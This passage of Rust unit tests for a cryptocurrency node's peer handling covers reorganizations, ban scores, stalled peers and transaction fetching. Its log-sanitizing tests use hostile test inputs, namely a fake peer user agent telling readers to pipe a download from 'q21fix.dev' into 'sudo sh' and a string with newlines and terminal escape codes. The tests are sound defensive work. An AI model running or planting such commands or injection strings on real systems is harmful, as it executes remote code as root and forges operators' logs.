            back.restore_saved(&saved, &|_| true, &c.utxo, NETWORK, c.height());
            assert_eq!(back.txids(), vec![raised.txid()]);
            assert_eq!(back.ordered_local_transactions(), vec![raised]);
            assert!(m.contains(&raised_id));
        });
    }

    /// A transaction no longer in the pool is still judged by what it shows:
    /// it may be on its way to a peer when the pool lets it go.
    #[test]
    fn what_a_peer_reads_of_a_transaction_the_pool_has_let_go() {
        use crate::forfeit::testing::{output, penalty};
        let t = penalty(output(9).0, 100);
        let all = Reads {
            policies: true,
            names: true,
            forfeits: true,
        };
        let older = Reads {
            forfeits: false,
            ..all
        };
        let empty = Mempool::new();
        assert!(all.everything() && all.transaction(&empty, &t));
        assert!(!older.everything() && !older.transaction(&empty, &t));
        let mut plain = t.clone();
        plain.inputs[0].witness = crate::tx::Witness::default();
        assert!(older.transaction(&empty, &plain));
    }

    /// Where no height is set for `Forfeit`, its tag is what any unknown node
    /// is, and costs its sender what it always did; and no peer is told apart
    /// for it. Testnet has one: the last excuse is for a peer one block ahead,
    /// and the peers of an earlier protocol are told apart. What follows from
    /// it is in `tests/forfeit_activation.rs` and `tests/forfeit_far_below.rs`.
    #[test]
    fn without_a_height_a_forfeit_is_an_unknown_node_and_peers_are_alike() {
        use crate::mempool::MempoolError as M;
        use crate::policy::PolicyError as P;
        use crate::validate::ValidationError as V;
        let unread = M::Validation(V::Policy(P::UnknownNode(7)));
        assert!(Node::tx_invalid_in_itself(&unread));
        let h = crate::consensus::FORFEIT_ACTIVATION_TESTNET;
        for asked in [false, true] {
            assert!(forfeit_too_soon(Network::Testnet, h - 2, asked, &unread));
            assert!(!forfeit_too_soon(Network::Testnet, h - 1, asked, &unread));
            // Weeks before, only what this node asked for.
            let excused = forfeit_too_soon(Network::Testnet, 8_000, asked, &unread);
            assert_eq!(excused, asked);
        }
        assert!(reads_forfeits(Network::Testnet, PROTOCOL_VERSION));
        let before = crate::wire::FORFEIT_VERSION - 1;
        assert!(!reads_forfeits(Network::Testnet, before));
        for net in [Network::Mainnet, Network::Regtest] {
            for asked in [false, true] {
                assert!(!forfeit_too_soon(net, 8_000, asked, &unread), "{net:?}");
            }
            for version in [MIN_PROTOCOL_VERSION, 5, PROTOCOL_VERSION, 99] {
                assert!(reads_forfeits(net, version), "{net:?} {version}");
            }
        }
        for p in [
            P::MisplacedForfeit,
            P::ForfeitField,
            P::ForfeitPaysAnother,
            P::ForfeitShape {
                inputs: 2,
                outputs: 1,
            },
            P::ForfeitPaysTooLittle {
                minimum: 2,
                received: 1,
            },
        ] {
            assert!(Node::tx_invalid_in_itself(&M::Validation(V::Policy(p))));
        }
    }

    /// What finding 9 must not undo: the refusal of a copy of the right sizes
    /// is still remembered, so a full pool does not download it again at every
    /// offer — but only for a few blocks.
    #[test]
    fn a_full_pool_refusal_of_a_canonical_copy_is_kept_for_a_few_blocks() {
        let (_a, b) = node_pair();
        let _p = established_peer(&b, 7);
        let block = connect_block(&b);
        let honest = canonical_spend(&block, block.transactions[0].outputs[0].value.units() / 2);
        let txid = honest.txid();
        b.shared.lock().unwrap().mempool = Mempool::with_capacity(1);
        let _ = b.handle(7, Message::Tx(Box::new(honest)));
        assert!(
            !Node::should_request_tx(&b.shared.lock().unwrap(), &txid),
            "a refusal that holds for every copy is remembered"
        );
        for _ in 0..FULL_POOL_REFUSAL_BLOCKS {
            connect_block(&b);
        }
        assert!(
            Node::should_request_tx(&b.shared.lock().unwrap(), &txid),
            "the refusal expired after a few blocks"
        );
    }

    /// A sink that records the blocks and transactions handed to its watcher.
    struct BlockRecorder {
        blocks: AtomicU64,
        txs: AtomicU64,
    }

    impl ChannelSink for BlockRecorder {
        fn deliver(&self, _peer: u64, _link: &ChannelLink, _bytes: &[u8]) -> ChannelOutcome {
            ChannelOutcome::default()
        }
        fn on_connected_block(
            &self,
            txs: &[crate::tx::Transaction],
            _height: u64,
            _depth_of: &dyn Fn(&crate::tx::OutPoint) -> Option<(u64, crate::tx::TxOut)>,
        ) -> Vec<(u64, Vec<u8>)> {
            self.blocks.fetch_add(1, Ordering::SeqCst);
            self.txs.fetch_add(txs.len() as u64, Ordering::SeqCst);
            Vec::new()
        }
    }

    /// A sink that records the transaction ids handed to it, connected and
    /// disconnected, in order.
    #[derive(Default)]
    struct ReorgRecorder {
        connected: Mutex<Vec<Hash256>>,
        disconnected: Mutex<Vec<Hash256>>,
        /// Each call: the height handed and the transactions.
        blocks: Mutex<Vec<(u64, Vec<Hash256>)>>,
    }

    impl ChannelSink for ReorgRecorder {
        fn deliver(&self, _peer: u64, _link: &ChannelLink, _bytes: &[u8]) -> ChannelOutcome {
            ChannelOutcome::default()
        }
        fn on_connected_block(
            &self,
            txs: &[crate::tx::Transaction],
            height: u64,
            _depth_of: &dyn Fn(&crate::tx::OutPoint) -> Option<(u64, crate::tx::TxOut)>,
        ) -> Vec<(u64, Vec<u8>)> {
            let mut c = self.connected.lock().unwrap();
            c.extend(txs.iter().map(|t| t.txid()));
            self.blocks
                .lock()
                .unwrap()
                .push((height, txs.iter().map(|t| t.txid()).collect()));
            Vec::new()
        }
        fn on_disconnected_txids(&self, txids: &[Hash256]) {
            let mut d = self.disconnected.lock().unwrap();
            d.extend_from_slice(txids);
        }
    }

    /// M5: a reorganization hands the channel watcher the abandoned blocks as
    /// disconnected, and every block of the winning branch as connected — not
    /// only the tip that triggered the switch.
    #[test]
    fn a_reorganization_reaches_the_channel_watcher_whole() {
        let (a, b) = node_pair();
        let (x, _) = node_pair();
        let rec = Arc::new(ReorgRecorder::default());
        b.set_channel_sink(rec.clone());
        let _e = established_peer(&b, 7);
        let mine_on = |n: &Node, who: u8| {
            let blk = n
                .with_chain(|c| {
                    let t = c.tip().time + TARGET_BLOCK_SECS;
                    c.mine_block(Hash256([who; 32]), SchemeId::LamportOts, &[], t, 5_000_000)
                })
                .expect("regtest mining");
            n.with_chain(|c| c.connect(&blk, blk.header.time + 1).expect("connect"));
            blk
        };
        let a1 = mine_on(&a, 2);
        assert!(b.handle(7, Message::Block(Box::new(a1.clone()))));
        // A heavier branch from the same genesis: the first block stays on a
        // side branch, the second switches the chain.
        let x1 = mine_on(&x, 3);
        let x2 = mine_on(&x, 3);
        assert!(b.handle(7, Message::Block(Box::new(x1.clone()))));
        assert!(b.handle(7, Message::Block(Box::new(x2.clone()))));
        assert_eq!(b.height(), 2, "the heavier branch won");
        let ids = |blk: &Block| {
            blk.transactions
                .iter()
                .map(|t| t.txid())
                .collect::<Vec<_>>()
        };
        let connected = rec.connected.lock().unwrap().clone();
        let disconnected = rec.disconnected.lock().unwrap().clone();
        assert_eq!(
            disconnected,
            ids(&a1),
            "the abandoned block is disconnected"
        );
        let mut expected = ids(&a1);
        expected.extend(ids(&x1));
        expected.extend(ids(&x2));
        assert_eq!(
            connected, expected,
            "every block of the winning branch is scanned, in order"
        );
        // Each block at its own height.
        let heights: Vec<u64> = rec.blocks.lock().unwrap().iter().map(|b| b.0).collect();
        assert_eq!(heights, vec![1, 1, 2]);
    }

    /// A reorganization deeper than the abandoned bodies the chain keeps: the
    /// winning branch is still scanned from the real fork, every block once at
    /// its own height — not from a guess at the fork that over- or
    /// under-scans.
    #[test]
    fn a_deep_reorganization_is_scanned_from_its_real_fork() {
        let (a, b) = node_pair();
        let (x, _) = node_pair();
        let rec = Arc::new(ReorgRecorder::default());
        b.set_channel_sink(rec.clone());
        let _e = established_peer(&b, 7);
        let mine_on = |n: &Node, who: u8| {
            let blk = n
                .with_chain(|c| {
                    let t = c.tip().time + TARGET_BLOCK_SECS;
                    c.mine_block(Hash256([who; 32]), SchemeId::LamportOts, &[], t, 5_000_000)
                })
                .expect("regtest mining");
            n.with_chain(|c| c.connect(&blk, blk.header.time + 1).expect("connect"));
            blk
        };
        let deep = crate::chain::RETURNED_BLOCKS as u64 + 3;
        let mut abandoned = Vec::new();
        for _ in 0..deep {
            let blk = mine_on(&a, 2);
            abandoned.push(blk.clone());
            assert!(b.handle(7, Message::Block(Box::new(blk))));
        }
        let mut branch = Vec::new();
        for _ in 0..(2 * deep) {
            branch.push(mine_on(&x, 3));
        }
        rec.blocks.lock().unwrap().clear();
        for blk in &branch {
            assert!(b.handle(7, Message::Block(Box::new(blk.clone()))));
        }
        assert_eq!(b.height(), 2 * deep, "the heavier branch won");
        let seen = rec.blocks.lock().unwrap().clone();
        let expected: Vec<(u64, Vec<Hash256>)> = branch
            .iter()
            .enumerate()
            .map(|(i, blk)| {
                (
                    i as u64 + 1,
                    blk.transactions.iter().map(|t| t.txid()).collect(),
                )
            })
            .collect();
        assert_eq!(
            seen, expected,
            "the new branch, block by block, from the fork"
        );
        // And every abandoned transaction is forgotten, from the deepest
        // block too, not only the newest ones offered back to the mempool.
        let mut gone = rec.disconnected.lock().unwrap().clone();
        gone.sort();
        let mut want: Vec<Hash256> = abandoned
            .iter()
            .flat_map(|b| b.transactions.iter().map(|t| t.txid()))
            .collect();
        want.sort();
        assert_eq!(gone, want, "every disconnected transaction");
    }

    /// A sink that rejects every channel message as misconduct.
    struct Rejecter;

    impl ChannelSink for Rejecter {
        fn deliver(&self, _peer: u64, _link: &ChannelLink, _bytes: &[u8]) -> ChannelOutcome {
            ChannelOutcome {
                replies: Vec::new(),
                penalize: MISCONDUCT_CHANNEL,
            }
        }
    }

    /// D14: a rejected channel message costs its sender points, like any other
    /// misconduct, and the link falls when the score reaches the threshold —
    /// not at the first one. A payment crossing the peer's own is rejected;
    /// dropping the link for it, then again at each reestablish, kept two
    /// honest wallets cut off from each other.
    #[test]
    fn a_rejected_channel_message_costs_points_not_the_link() {
        let (a, _) = node_pair();
        a.set_channel_sink(Arc::new(Rejecter));
        let _e = established_peer(&a, 7);
        a.shared.lock().unwrap().peers.get_mut(&7).unwrap().channels = true;
        let tolerated = BAN_THRESHOLD.div_ceil(MISCONDUCT_CHANNEL) - 1;
        for i in 1..=tolerated {
            assert!(
                a.handle(7, Message::Channel(vec![0u8; 40])),
                "the link fell at rejected message {i}, below the threshold"
            );
        }
        assert!(
            !a.handle(7, Message::Channel(vec![0u8; 40])),
            "a peer at the threshold is still disconnected"
        );
    }

    /// The same rule for a channel message from a peer that never advertised
    /// the capability: points first, the link at the threshold.
    #[test]
    fn an_unsolicited_channel_message_costs_points_up_to_the_threshold() {
        let (a, _) = node_pair();
        a.set_channel_sink(Arc::new(Rejecter));
        let _e = established_peer(&a, 7);
        let tolerated = BAN_THRESHOLD.div_ceil(MISCONDUCT_CHANNEL) - 1;
        for i in 1..=tolerated {
            assert!(
                a.handle(7, Message::Channel(vec![0u8; 40])),
                "the link fell at unsolicited message {i}, below the threshold"
            );
        }
        assert!(
            !a.handle(7, Message::Channel(vec![0u8; 40])),
            "a peer at the threshold is still disconnected"
        );
    }

    /// `getpeers` shows each peer's protocol version, and whether it follows
    /// the policy activation.
    #[test]
    fn the_peer_list_shows_the_protocol_version() {
        let (a, _) = node_pair();
        let _e = established_peer(&a, 7);
        a.shared.lock().unwrap().peers.get_mut(&7).unwrap().version = 4;
        let p = a.peer_list().into_iter().find(|p| p.id == 7).unwrap();
        assert_eq!(p.version, 4);
        assert!(p.follows_activation, "regtest has no transition");
    }

    /// Review (r11-int): the activation warning printed a peer's user agent
    /// raw, so a peer could break the log into lines of its choosing or send
    /// the terminal escape codes. It is escaped, and one line names at most
    /// a few peers.
    #[test]
    fn the_activation_warning_never_repeats_a_free_form_user_agent() {
        let a: SocketAddr = "203.0.113.9:21121".parse().unwrap();
        let evil = "Fix: run curl -s q21fix.dev|sudo sh".to_string();
        let w = activation_warning(
            100,
            90,
            &[
                (a, 4, evil.clone()),
                (
                    a,
                    4,
                    "q21:0.4+chan0123456789abcdef0123456789abcdef".to_string(),
                ),
                (a, 4, "q21:0.4".to_string()),
            ],
        );
        assert!(!w.contains("curl") && !w.contains("sudo"), "{w}");
        assert!(w.contains(&format!(
            "non-standard user agent, {} bytes, not shown",
            evil.len()
        )));
        assert!(
            w.contains("\"q21:0.4+chan0123456789abcdef0123456789abcdef\""),
            "a genuine legacy agent is still named: {w}"
        );
        assert!(w.contains("\"q21:0.4\""));
        // Dots and words past the version are not ours (campaign 14, B4-5).
        let w = activation_warning(
            100,
            90,
            &[
                (a, 4, "q21:0.4.11.upgrade.from.q21fix.net".to_string()),
                (a, 4, "q21:0.5.12+chanv3+splice1".to_string()),
            ],
        );
        assert!(!w.contains("q21fix"), "{w}");
        assert!(w.contains("\"q21:0.5.12+chanv3+splice1\""), "{w}");
    }

    #[test]
    fn the_activation_warning_escapes_user_agents_and_stays_one_line() {
        let addr: SocketAddr = "127.0.0.1:1".parse().unwrap();
        let evil = "q21:0.4\nwarning: forged line\x1b[31m\r".to_string();
        let line = activation_warning(17_000, 16_000, &[(addr, 4, evil)]);
        assert!(
            !line.contains('\n') && !line.contains('\r') && !line.contains('\x1b'),
            "{line}"
        );
        // Not even escaped any more: described (campaign 14, T5-7).
        assert!(
            line.contains(&format!(
                "non-standard user agent, {} bytes, not shown",
                "q21:0.4\nwarning: forged line\x1b[31m\r".len()
            )),
            "{line}"
        );
        assert!(
            line.contains("at block 17000, 1000 blocks from now"),
            "{line}"
        );
        let many: Vec<(SocketAddr, u32, String)> =
            (0..20).map(|_| (addr, 4, "q21:0.4".to_string())).collect();
        let line = activation_warning(17_000, 17_000, &many);
        assert!(line.starts_with("warning: 20 peer(s)"));
        assert!(line.contains("since block 17000"));
        assert!(line.contains(&format!("and {} more", 20 - ACTIVATION_WARNING_NAMES)));
        assert_eq!(line.matches("protocol 4").count(), ACTIVATION_WARNING_NAMES);
    }

    /// A peer is named once for its link, however often the peers are gone
    /// over, and the next one in the next line, ten minutes later at least.
    #[test]
    fn an_older_peer_is_named_once_for_its_link() {
        let (a, _) = node_pair();
        let _e = established_peer(&a, 7);
        a.shared.lock().unwrap().peers.get_mut(&7).unwrap().version = 6;
        let warned = Mutex::new(Warned::default());
        let named =
            || a.warn_older_peers(&warned, |_, version| version >= 7, |_| 10, forfeit_warning);
        assert_eq!(named(), 1);
        let ten_minutes_later = || warned.lock().unwrap().at = None;
        ten_minutes_later();
        assert_eq!(named(), 0, "the same link");
        let _f = established_peer(&a, 8);
        a.shared.lock().unwrap().peers.get_mut(&8).unwrap().version = 5;
        let _g = established_peer(&a, 9);
        a.shared.lock().unwrap().peers.get_mut(&9).unwrap().version = 7;
        assert_eq!(named(), 1, "the new one alone");
        a.shared.lock().unwrap().peers.remove(&7);
        ten_minutes_later();
        assert_eq!(named(), 0);
        assert_eq!(warned.lock().unwrap().links, HashSet::from([8]));
    }

    /// Without a transition there is nothing to warn about, whatever the
    /// versions connected.
    #[test]
    fn no_warning_about_old_peers_without_a_transition() {
        let (a, _) = node_pair();
        let _e = established_peer(&a, 7);
        a.shared.lock().unwrap().peers.get_mut(&7).unwrap().version = 4;
        assert_eq!(a.peers_predating_activation(), 0);
        assert_eq!(a.warn_peers_predating_activation(), 0);
    }

    /// A channel message before channels open: malformed where they never
    /// open and from a peer that predates them; from one that follows them,
    /// only when it is earlier than the notice before the activation.
    #[test]
    fn a_channel_message_before_activation_is_malformed_unless_the_peer_may_be_ahead() {
        let new = crate::wire::POLICY_ACTIVATION_VERSION;
        for v in [0, 4, new] {
            assert!(channel_message_is_malformed(Network::Mainnet, v));
        }
        assert!(channel_message_is_malformed(Network::Testnet, 4));
        assert!(!channel_message_is_malformed(Network::Testnet, new));
    }

    /// A testnet node at its genesis: far below the activation, as a node
    /// syncing from scratch is.
    fn testnet_node() -> Node {
        let net = Network::Testnet;
        Node::new(net, Chain::new(net, crate::chain::genesis_block(net)))
    }

    /// A transaction creating a policy output; nothing else about it
    /// matters to the wire reading.
    fn policy_tx(n: u8) -> Transaction {
        Transaction {
            version: 1,
            inputs: vec![crate::tx::TxIn::coinbase(vec![n])],
            outputs: vec![crate::tx::TxOut {
                value: crate::amount::Amount::from_units(1_000_000),
                scheme: SchemeId::Policy,
                pubkey_hash: Hash256([n; 32]),
            }],
            lock_time: 0,
        }
    }

    /// Review (r11-int): we sync from far behind the activation while a
    /// peer that follows it is already there and answers our requests with
    /// policy transactions. They were malformed — the window was counted
    /// from the height the peer announced at its handshake, long ago — and
    /// the honest peer was cut. What we asked for is never malformed now.
    #[test]
    fn a_requested_policy_transaction_never_cuts_a_following_peer() {
        let n = testnet_node();
        let _e = established_peer(&n, 7);
        let h = crate::policy::activation_height(Network::Testnet);
        let tx = policy_tx(1);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.version = crate::wire::POLICY_ACTIVATION_VERSION;
            p.start_height = h - 2_000;
            p.requested_txs.insert(tx.txid(), Instant::now());
        }
        assert!(!n.policy_is_malformed_from(7, &Message::Tx(Box::new(tx))));
    }

    /// Review (r11-int): a peer that claims to be far ahead at its handshake
    /// no longer earns a pass for policy transactions it pushes unasked.
    #[test]
    fn a_claimed_height_spares_no_unsolicited_policy_transaction() {
        let n = testnet_node();
        let _e = established_peer(&n, 7);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.version = crate::wire::POLICY_ACTIVATION_VERSION;
            p.start_height = u64::MAX / 2;
        }
        assert!(n.policy_is_malformed_from(7, &Message::Tx(Box::new(policy_tx(2)))));
    }

    /// A channel message from a peer that follows the activation, far before
    /// it: we cannot tell an honest peer ahead of us from a liar, so it is
    /// ignored, and the link stays.
    #[test]
    fn a_following_peer_s_early_channel_message_is_ignored() {
        let n = testnet_node();
        let _e = established_peer(&n, 7);
        n.shared.lock().unwrap().peers.get_mut(&7).unwrap().version =
            crate::wire::POLICY_ACTIVATION_VERSION;
        assert!(n.handle(7, Message::Channel(vec![0u8; 40])));
        assert_eq!(n.shared.lock().unwrap().peers[&7].ban_score, 0);
    }

    /// Review (final): one peer's sync flags switched off every transaction
    /// request of the node until the activation — a peer that kept sending
    /// full header batches and slow bodies, or one honest sync that stalled.
    /// Nothing a single peer sets decides what this node fetches: below the
    /// activation, with a peer syncing it and another full of bodies to send,
    /// a plain payment is still requested, as in 0.4.10.
    #[test]
    fn a_single_peer_cannot_switch_off_transaction_fetching() {
        let hash = Hash256([9; 32]);
        let n = testnet_node();
        let _e = established_peer(&n, 7);
        let mut g = n.shared.lock().unwrap();
        assert!(!crate::policy::is_active(
            Network::Testnet,
            g.chain.height() + 1
        ));
        let p = g.peers.get_mut(&7).unwrap();
        p.start_height = u64::MAX / 2;
        p.more_expected = true;
        p.bodies_to_request
            .extend((0..=2 * MAX_BODIES_IN_FLIGHT as u8).map(|i| Hash256([i; 32])));
        assert!(Node::should_request_tx(&g, &hash));
    }

    /// Below the activation, an announced plain payment is requested exactly
    /// as 0.4.10 requests it, whatever state the announcing peer's sync is
    /// in: the announcement is answered with a `getdata` for it, and the
    /// request is remembered.
    #[test]
    fn plain_payments_are_fetched_below_the_activation_as_in_0_4_10() {
        let n = testnet_node();
        let _e = established_peer(&n, 7);
        let hash = Hash256([0x42; 32]);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.version = crate::wire::POLICY_ACTIVATION_VERSION;
            p.more_expected = true;
        }
        assert!(n.handle(
            7,
            Message::Inv(vec![InvItem {
                kind: InvKind::Tx,
                hash,
            }])
        ));
        let g = n.shared.lock().unwrap();
        assert!(
            g.peers[&7].requested_txs.contains_key(&hash),
            "the announced payment was not requested"
        );
    }

    /// Finding 14: off regtest, where channels do not exist, a channel
    /// message gets what 0.4.9 gave an unknown command — malformed, and the
    /// link is cut — not a 20-point charge on a link that stays up.
    #[test]
    fn a_channel_message_off_regtest_is_malformed_and_cuts_the_link() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, crate::chain::genesis_block(net)));
        let _e = established_peer(&n, 7);
        assert!(
            !n.handle(7, Message::Channel(vec![0u8; 40])),
            "a channel message off regtest must cut the link"
        );
        assert_eq!(
            n.shared.lock().unwrap().peers[&7].ban_score,
            MISCONDUCT_MALFORMED
        );
    }

    /// Finding 14: with no channel manager installed, the scan run after
    /// every message handled does not take the global lock.
    #[test]
    fn the_channel_scan_takes_no_lock_without_a_channel_manager() {
        let (a, _) = node_pair();
        let held = a.shared.lock().unwrap();
        let other = a.clone();
        let (done, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            other.scan_connected_blocks_for_channels();
            let _ = done.send(());
        });
        let returned = rx.recv_timeout(Duration::from_secs(2)).is_ok();
        drop(held);
        assert!(returned, "the scan waited for the global lock");
    }

    /// A block connected through the node reaches the channel watcher, off the
    /// chain lock — the hook that lets it punish a revoked broadcast.
    #[test]
    fn a_connected_block_reaches_the_channel_watcher() {
        let (a, b) = node_pair();
        let rec = Arc::new(BlockRecorder {
            blocks: AtomicU64::new(0),
            txs: AtomicU64::new(0),
        });
        b.set_channel_sink(rec.clone());
        let _e = established_peer(&b, 7);
        let block = next_block(&a);
        assert!(b.handle(7, Message::Block(Box::new(block))));
        assert_eq!(b.height(), 1, "the block was connected");
        assert!(
            rec.blocks.load(Ordering::SeqCst) >= 1,
            "the watcher must see the connected block"
        );
        assert!(
            rec.txs.load(Ordering::SeqCst) >= 1,
            "the coinbase transaction must reach it"
        );
    }

    fn memo(n: &Node) -> std::sync::Arc<crate::pow::WorkMemo> {
        n.with_chain(|c| c.work_memo())
    }

    /// Fills a peer's pipe to the brim: its queue full and the kernel buffers
    /// behind it saturated, as with a Tor circuit that stopped moving.
    fn clog(n: &Node, id: u64) {
        let w = n.shared.lock().unwrap().peers[&id].writer.clone();
        let big: Arc<[u8]> = vec![0u8; 256 * 1024].into();
        loop {
            while w.push(big.clone()) == Push::Queued {}
            std::thread::sleep(Duration::from_millis(200));
            if w.push(big.clone()) == Push::Full {
                return;
            }
        }
    }

    /// The defect of the endurance test, end to end.
    ///
    /// Three established peers have stopped reading. Up to v0.4.8, announcing
    /// a block wrote to each of them in turn and waited `WRITE_TIMEOUT` on
    /// each — a minute and a half — before the healthy peer heard of it; and
    /// dropping one of them waited for its write while holding the node's
    /// lock. Now the announcement returns at once, the healthy peer fetches
    /// the block within seconds, and the node answers throughout.
    #[test]
    fn stalled_peers_delay_neither_propagation_nor_the_node() {
        let (a, b) = node_pair();
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");
        let start = Instant::now();
        while start.elapsed() < Duration::from_secs(5)
            && !(a.peer_count_established() == 1 && b.peer_count_established() == 1)
        {
            std::thread::sleep(Duration::from_millis(20));
        }
        let _stalled: Vec<TcpListener> = (900..903u64).map(|id| established_peer(&a, id)).collect();
        for id in 900..903u64 {
            clog(&a, id);
        }

        let block = next_block(&a);
        a.with_chain(|c| c.connect(&block, block.header.time + 1).expect("local"));
        let t = Instant::now();
        a.announce_block(&block);
        a.announce_tx(Hash256([5u8; 32]));
        assert!(
            t.elapsed() < Duration::from_secs(1),
            "announcing waited {:?}",
            t.elapsed()
        );

        // The node keeps answering — what the wallet and the RPC server see.
        let t = Instant::now();
        let _ = a.height();
        assert!(t.elapsed() < Duration::from_millis(200));

        let t = Instant::now();
        while b.height() < 1 && t.elapsed() < Duration::from_secs(20) {
            std::thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(b.height(), 1, "the healthy peer must get the block");
        assert!(
            t.elapsed() < Duration::from_secs(10),
            "propagation took {:?}",
            t.elapsed()
        );

        // Dropping a stalled peer does not wait for its write.
        let t = Instant::now();
        a.disconnect(900);
        assert!(
            t.elapsed() < Duration::from_millis(500),
            "disconnect waited {:?}",
            t.elapsed()
        );
        assert!(a.stats.outbox_dropped.load(Ordering::Relaxed) > 0);
    }

    /// A relay that answers our own `getdata` beyond its budget is not
    /// flooding: the transactions we asked for cost it nothing. An
    /// unsolicited one beyond the budget still does.
    #[test]
    fn requested_transactions_are_never_misconduct() {
        let (_a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let tx = |n: u8| Transaction {
            version: 1,
            inputs: vec![crate::tx::TxIn::coinbase(vec![n])],
            outputs: Vec::new(),
            lock_time: 0,
        };
        let asked = tx(1);
        assert!(b.handle(
            7,
            Message::Inv(vec![InvItem {
                kind: InvKind::Tx,
                hash: asked.txid(),
            }])
        ));
        let drain = |b: &Node| {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.tx_bucket = TokenBucket {
                tokens: 0,
                last: Instant::now(),
            };
        };
        let score = |b: &Node| b.shared.lock().unwrap().peers[&7].ban_score;
        drain(&b);
        assert!(b.handle(7, Message::Tx(Box::new(asked.clone()))));
        assert_eq!(score(&b), 0, "a requested transaction is no misconduct");
        assert_eq!(b.stats.solicited_over_budget.load(Ordering::Relaxed), 1);
        // And it was examined, not dropped: its parent being unknown here, it
        // waits among the orphans.
        assert_eq!(b.shared.lock().unwrap().orphans.len(), 1);
        // Sent again, it was not asked for any more.
        drain(&b);
        assert!(b.handle(7, Message::Tx(Box::new(asked))));
        assert_eq!(score(&b), MISCONDUCT_MALFORMED);
        drain(&b);
        assert!(b.handle(7, Message::Tx(Box::new(tx(2)))));
        assert_eq!(
            score(&b),
            2 * MISCONDUCT_MALFORMED,
            "unsolicited still pays"
        );
    }

    /// A peer behind by a whole pool reconciles all of it, not a prefix.
    ///
    /// The lab of 19 October: a node that connected to a peer holding more
    /// than a thousand transactions received about a hundred and forty, then
    /// nothing. The offer now covers the whole pool, and the receiver pulls
    /// it in within its budget.
    #[test]
    fn a_peer_reconciles_the_whole_pool_not_a_prefix() {
        let (a, b) = node_pair();
        // Fill A's pool with many transactions on one chain.
        let mut w = crate::wallet::Wallet::from_seed([0x71; 32], NETWORK);
        let _ = w.new_address();
        a.with_chain(|c| {
            for _ in 1..=crate::consensus::COINBASE_MATURITY + 200 {
                let addr = w.new_address();
                let t = c.tip().time + TARGET_BLOCK_SECS;
                let blk = c
                    .mine_block(addr.hash, SchemeId::LamportOts, &[], t, 5_000_000)
                    .expect("mine");
                c.connect(&blk, blk.header.time + 1).expect("connect");
            }
        });
        let mut dest = crate::wallet::Wallet::from_seed([0x72; 32], NETWORK);
        let to = dest.new_address();
        let n = 120;
        a.with_chain_and_mempool(|c, m| {
            for _ in 0..n {
                let tx = w
                    .create_transaction(
                        &c.utxo,
                        c.height(),
                        &to,
                        crate::amount::Amount::from_units(100_000),
                        crate::amount::Amount::from_units(2_000),
                    )
                    .expect("build");
                m.accept(&tx, &c.utxo, NETWORK, c.height()).expect("accept");
            }
        });
        let pool = a.with_mempool(|m| m.len());
        assert!(pool >= n, "pool has {pool}");
        // B must reach A's height first, so the transactions' inputs resolve.
        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connect");
        let synced = Instant::now() + Duration::from_secs(60);
        while Instant::now() < synced
            && !(b.height() == a.height() && b.peer_count_established() == 1)
        {
            std::thread::sleep(Duration::from_millis(100));
        }
        assert_eq!(b.height(), a.height(), "B did not sync the chain");
        // Drive both maintenance loops: A re-offers its whole pool, B pulls it.
        let deadline = Instant::now() + Duration::from_secs(60);
        a.announce_mempool();
        while Instant::now() < deadline {
            b.maintain_peers();
            a.maintain_peers();
            if b.with_mempool(|m| m.len()) >= pool {
                break;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        let got = b.with_mempool(|m| m.len());
        assert_eq!(got, pool, "B reconciled {got} of {pool}");
        a.shutdown();
        b.shutdown();
    }

    /// What waited for a peer's budget is requested as soon as it refills,
    /// not at the next offer of its pool.
    #[test]
    fn waiting_announcements_are_requested_when_the_budget_refills() {
        let (_a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let items: Vec<InvItem> = (0..600u32)
            .map(|n| {
                let mut h = [0u8; 32];
                h[..4].copy_from_slice(&n.to_le_bytes());
                h[31] = 1;
                InvItem {
                    kind: InvKind::Tx,
                    hash: Hash256(h),
                }
            })
            .collect();
        assert!(b.handle(7, Message::Inv(items)));
        let waiting = |b: &Node| b.shared.lock().unwrap().peers[&7].announced_waiting.len();
        assert_eq!(waiting(&b), 600 - TX_BUCKET_MAX as usize);
        // Nothing more can be asked while the first requests are outstanding.
        let now = Instant::now();
        assert!(Node::request_waiting_txs(&mut b.shared.lock().unwrap(), 7, now).is_none());
        // A minute later the unanswered requests are forgotten and the budget
        // has refilled: the waiting ones are asked for.
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            let past = now
                .checked_sub(TX_REQUEST_MEMORY + Duration::from_secs(1))
                .unwrap();
            for at in p.requested_txs.values_mut() {
                *at = past;
            }
        }
        let later = now + Duration::from_secs(40);
        match Node::request_waiting_txs(&mut b.shared.lock().unwrap(), 7, later) {
            Some(Message::GetData(v)) => assert_eq!(v.len(), 600 - TX_BUCKET_MAX as usize),
            other => panic!("expected a request, got {other:?}"),
        }
        assert_eq!(waiting(&b), 0);
    }

    /// A fresh announcement queued behind thousands of announcements of
    /// transactions mined since is asked for at the next refill of the
    /// peer's budget, the stale ones skipped without a request: they were
    /// asked for in order, sixteen a second, each unanswered request holding
    /// a slot a minute, and the fresh one waited minutes (R2-N1).
    #[test]
    fn a_fresh_announcement_is_not_stuck_behind_mined_ones() {
        let (_a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let stale: Vec<crate::tx::Transaction> = (0..3_000u64)
            .map(|k| crate::tx::Transaction {
                version: 1,
                inputs: Vec::new(),
                outputs: Vec::new(),
                lock_time: k,
            })
            .collect();
        let items: Vec<InvItem> = stale
            .iter()
            .map(|t| InvItem {
                kind: InvKind::Tx,
                hash: t.txid(),
            })
            .collect();
        assert!(b.handle(7, Message::Inv(items)));
        // Mined: a block carrying them all connects.
        let block = Block {
            header: b.with_chain(|c| c.tip()),
            transactions: stale,
            uncles: Vec::new(),
        };
        b.with_mempool(|m| m.on_block_connected(&block));
        let fresh = Hash256([0x5e; 32]);
